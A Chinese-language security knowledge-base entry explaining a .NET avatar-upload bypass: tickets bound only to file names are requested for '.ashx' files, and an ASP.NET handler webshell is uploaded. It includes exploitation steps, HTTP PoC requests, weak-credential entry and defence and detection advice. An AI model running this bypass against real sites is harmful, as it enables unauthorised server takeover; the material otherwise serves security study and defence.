---
id: web-generic-file-upload-dotnet-ticket-filename-binding-ashx-webshell
title: .NET 头像上传先领 ticket 且 ticket 与文件名绑定：为 .ashx 申请 ticket 后上传，绕过扩展名限制落 WebShell
type: scenario
domain: web
path: web/generic/file-upload
technique: dotnet-upload-ticket-filename-binding-ashx-webshell
tags:
- dotnet
- aspnet
- file-upload
- ticket
- webshell
- ashx
- post-auth
- closed-source
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-23'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:40:52+08:00'
  notes: 已对照原文与图06/07/10/11核对：GetUpload按fileName签发ticket、ticket与上传文件名同名绑定、改test.aspx即error、为test.ashx重签ticket后上传返回20200518072159123.ashx，字段fileToUpload/directory/ticket/nametype均属实；未验证点：产品名与版本未知，.ashx马为通用WebHandler示例，原文以时间戳.ashx落地证明执行。
url: /docs/web/generic/file-upload/web-generic-file-upload-dotnet-ticket-filename-binding-ashx-webshell/
draft: false
kb_aliases:
- .NET 上传 ticket
- GetUpload ticket
- ticket 与文件名绑定
- 头像上传 getshell
- ashx webshell
- fileToUpload directory ticket
---

## 一句话结论

某闭源 .NET 系统的头像/文件上传分两步：先用 JSON `{"fileName":"test.jpg"}` 调 `GetUpload` 接口领取一个与**文件名**绑定的 `ticket`，再在 multipart 上传（`fileToUpload`、`directory`、`ticket`、`nametype`）中带上该 ticket；服务端只校验 ticket 与本次上传文件名是否匹配，并不限制扩展名。把文件名换成 `test.ashx` 并重新申请对应 ticket，即可上传 `.ashx` WebHandler 到 Web 可访问目录（原文返回 `20200518072159123.ashx`），取得 WebShell。

## 原理

- **上传分两步**：
  1. 取 ticket：`POST <GetUpload 接口>`，请求体 `{"fileName":"test.jpg"}`，响应 `{"d":"09328D4F0BD81B15EE9BCDB4E9F535CB"}`。
  2. 上传文件：`multipart/form-data`，字段为 `fileToUpload`（文件，`filename="test.jpg"`）、`directory`（如 `UserFiles/Blog/admin/BasicFiles`）、`ticket`（上一步的值）、`nametype`；响应返回服务端实际落盘文件名（如 `20200518071051778.jpg`）。
- **ticket 与文件名绑定**：用 `test.jpg` 的 ticket 发送 `filename="test.ashx"` 的上传，返回 `error`；换一个同内容的 `ss.jpg` 但 ticket 不匹配也返回 `error`。说明失败原因不是「扩展名白名单」，而是 ticket 与 `fileToUpload` 文件名不一致——服务端把 ticket 当作本次上传的授权凭证，且签发时按文件名生成。
- **绕过点**：ticket 签发接口对 `fileName` 没有扩展名限制。先请求 `{"fileName":"test.ashx"}` 拿到对应 ticket，再以 `filename="test.ashx"` 上传同一文件，服务端校验通过并按原扩展名保存（`20200518072159123.ashx`）。整个过程中没有任何地方检查「只允许图片扩展名」。
- **为什么能执行**：ASP.NET/IIS 对 `.ashx`（WebHandler）按注册的 handler 解析执行，文件落在站点 `UserFiles/` 等 Web 可访问目录，访问即触发 handler 代码。
- **前置入口**：原文先通过页面源码中的特有 AJAX 路径 `/Service/****.asmx/Get*****` 做指纹，用 FOFA 搜同程序站点，在厂商测试站用 `admin/admin` 弱口令登录后才发现该上传点；这属于如何拿到后台的路径，不是上传绕过的必要条件（任何能访问该上传功能的后台账号均可）。
- **危害**：后台会话（或弱口令）→ 上传任意扩展名文件 → WebShell / 服务器权限。

## 触发条件

- 目标为使用该 ticket 上传机制（`GetUpload` + `fileToUpload/directory/ticket/nametype`）的 .NET 系统（原文未给出产品名与版本，端点与参数名已部分打码）。
- 攻击者能访问后台文件/头像上传功能（原文为厂商测试站 admin/admin 弱口令进入）。
- ticket 接口对 fileName 的扩展名不做限制，上传端只比对 ticket 与文件名。
- `UserFiles` 等上传目录位于 Web 根下，IIS 对 `.ashx`/`.aspx` 正常解析。

## 利用步骤

1. 抓取正常头像上传请求，记录两个请求：`GetUpload`（JSON `fileName`）与 multipart 上传（`fileToUpload`/`directory`/`ticket`/`nametype`）。
2. 验证绑定关系：保持 `test.jpg` 的 ticket 不变，把上传 filename 改为 `test.aspx`，收到 `error`；再用同内容 `ss.jpg` 配旧 ticket 仍 `error`，排除「扩展名白名单」判断。
3. 为恶意扩展名申请 ticket：`POST {"fileName":"test.ashx"}`，得到新 ticket（如 `4B7C9FD4B45A9E9D00A4A2C7...`）。
4. 构造 multipart：`fileToUpload` 的 filename 为 `test.ashx`（与 ticket 对应），内容为 `<%@ WebHandler Language="C#" class="Handler" %> ...` 的 handler 马；`ticket` 用第 3 步值；`directory` 沿用原值。
5. 上传成功，响应返回 `20200518072159123.ashx`；访问 `http://target/UserFiles/<directory>/20200518072159123.ashx` 执行 WebShell 逻辑。

## PoC

```http
POST /<GetUpload 接口> HTTP/1.1
Host: target
Content-Type: application/json

{"fileName":"test.ashx"}
```

```text
HTTP/1.1 200 OK
{"d":"4B7C9FD4B45A9E9D00A4A2C7XXXXXXXX"}
```

```http
POST /<上传接口> HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX

------WebKitFormBoundaryX
Content-Disposition: form-data; name="fileToUpload"; filename="test.ashx"
Content-Type: image/jpeg

<%@ WebHandler Language="C#" class="Handler" %>
using System; using System.Web;
public class Handler : IHttpHandler {
  public void ProcessRequest(HttpContext context) {
    context.Response.ContentType = "text/plain";
    context.Response.Write("ok");
  }
  public bool IsReusable { get { return false; } }
}
------WebKitFormBoundaryX
Content-Disposition: form-data; name="directory"

UserFiles/Blog/admin/BasicFiles
------WebKitFormBoundaryX
Content-Disposition: form-data; name="ticket"

4B7C9FD4B45A9E9D00A4A2C7XXXXXXXX
------WebKitFormBoundaryX
Content-Disposition: form-data; name="nametype"

------WebKitFormBoundaryX--
```

响应返回 `20200518072159123.ashx` 即落盘成功。

## 变体与关联

- 变体：`.ashx` 可换 `.aspx`、`.asmx` 等目标环境解析的扩展名，取决于 WAF/服务器；ticket 可按任意文件名重新签发。
- 变体：若 ticket 接口只按文件名哈希生成（如 `md5(fileName)` 等），可预测/复用；原文的 ticket 值固定返回同一文件名同一 hash，可据此扩展批量上传。
- 关联：[[web-generic-file-upload-dotnet-svc-extension-20w-junk-comment-waf-bypass]]（同文章：有 WAF 时如何把 .ashx 传上去）；[[web-generic-file-upload-extension-blacklist-trailing-space]]（扩展名校验类绕过）。
- 边界：修复方式为上传端按白名单校验扩展名或 ticket 增加扩展名/内容约束；若目录禁止脚本执行或 IIS 未注册对应 handler，则文件不执行。

## 检测与防御

- 防御：ticket 签发与校验只解决「请求与文件名一致」，不能代替扩展名白名单；上传接口必须按业务白名单（如 jpg/png）校验扩展名与 MIME，并重命名/落盘到非执行目录。
- 防御：上传目录配置禁止脚本执行（IIS 请求筛选/处理程序映射），对 `UserFiles` 等目录设置静态文件处理。
- 检测：`GetUpload` 的 `fileName` 出现 `.ashx/.aspx/.asmx/.svc` 等可执行扩展名；multipart 上传的 `fileToUpload` 文件名与 ticket 签发文件名一致但扩展名异常；Web 日志访问 `UserFiles/*.ashx` 返回 200。
- 检测：ticket 值短时间被同一账号多次申请、文件名相近的批量请求。
